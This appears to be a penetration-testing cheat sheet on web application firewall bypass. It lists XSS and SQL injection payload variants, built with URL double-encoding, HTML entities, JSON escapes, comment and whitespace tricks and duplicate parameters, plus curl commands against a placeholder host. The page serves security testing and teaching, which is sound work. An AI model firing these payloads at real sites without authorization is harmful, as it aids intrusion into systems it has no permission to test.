---
title: WAF Bypass
description: >-
  Controlled syntax and encoding comparisons for request normalization differences between a WAF and an application.
icon: shield-halved
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# WAF Bypass

## WAF Bypass — Cheat Sheet

{% hint style="info" %}
**What is WAF Bypass?**

WAF bypass exploits differences between the firewall's interpretation of a request and the backend's interpretation. A variant is useful only when it reaches the same application sink and preserves the intended syntax; a changed status code alone is not proof.
{% endhint %}

<details open>

<summary>Encoding and Canonicalization</summary>

{% code title="Compare URL encoding stages" overflow="wrap" %}
```text
q=%3Csvg%20onload%3Dalert%281%29%3E
q=%253Csvg%2520onload%253Dalert%25281%2529%253E
```
{% endcode %}

Second-stage decoding must occur for the double-encoded form to become HTML.

{% code title="Send an exact encoded query" overflow="wrap" %}
```bash
curl --path-as-is -i 'https://app.example/search?q=%253Csvg%2520onload%253Dalert%25281%2529%253E'
```
{% endcode %}

Record backend behavior and reflection context alongside the firewall response.

{% code title="Compare HTML event encoding" overflow="wrap" %}
```html
<img src="missing-marker" onerror="&#x61;lert(1)">
```
{% endcode %}

Entities decode in HTML attribute values. They do not generally decode as executable markup in ordinary text.

{% code title="Compare SQL keyword case" overflow="wrap" %}
```sql
' UnIoN SeLeCt NULL,NULL-- -
```
{% endcode %}

Case insensitivity is engine-dependent; -- comment spacing matters in MySQL.

</details>

<details open>

<summary>Whitespace and Syntax</summary>

{% code title="Use comments as SQL separators" overflow="wrap" %}
```sql
' UNION/**/SELECT NULL,NULL-- -
```
{% endcode %}

Check that comments are legal at those positions for the selected database.

{% code title="Compare encoded whitespace" overflow="wrap" %}
```text
q=%27%20UNION%09SELECT%20NULL%2CNULL--%20
q=%27%20UNION%0ASELECT%20NULL%2CNULL--%20
```
{% endcode %}

Tabs and newlines can normalize differently from spaces.

{% code title="Compare an unquoted HTML attribute" overflow="wrap" %}
```html
<svg onload=alert(1)>
```
{% endcode %}

The relevant constraint is the actual HTML context and browser parse, not the keyword alone.

{% code title="Compare JSON escape decoding" overflow="wrap" %}
```json
{"search":"\u003csvg onload=alert(1)\u003e"}
```
{% endcode %}

A JSON parser decodes the escapes. Execution still requires an unsafe downstream HTML sink.

</details>

<details open>

<summary>Parameter and Media-Type Handling</summary>

{% code title="Compare duplicate parameter order" overflow="wrap" %}
```text
?q=plain-marker&q=%3Csvg%20onload%3Dalert%281%29%3E
?q=%3Csvg%20onload%3Dalert%281%29%3E&q=plain-marker
```
{% endcode %}

Determine whether each layer uses first, last, or combined values.

{% code title="Compare supported request encodings" overflow="wrap" %}
```bash
curl -i 'https://app.example/search' --data-urlencode 'q=syntax-marker'
curl -i 'https://app.example/search' -H 'Content-Type: application/json' --data '{"q":"syntax-marker"}'
```
{% endcode %}

Only accepted backend formats are relevant. Match the same field and effect.

{% code title="Preserve the encoded path" overflow="wrap" %}
```bash
curl --path-as-is -i 'https://app.example/api/%2e/search?q=syntax-marker'
```
{% endcode %}

This tests path normalization; it does not establish injection or access-control bypass on its own.

</details>

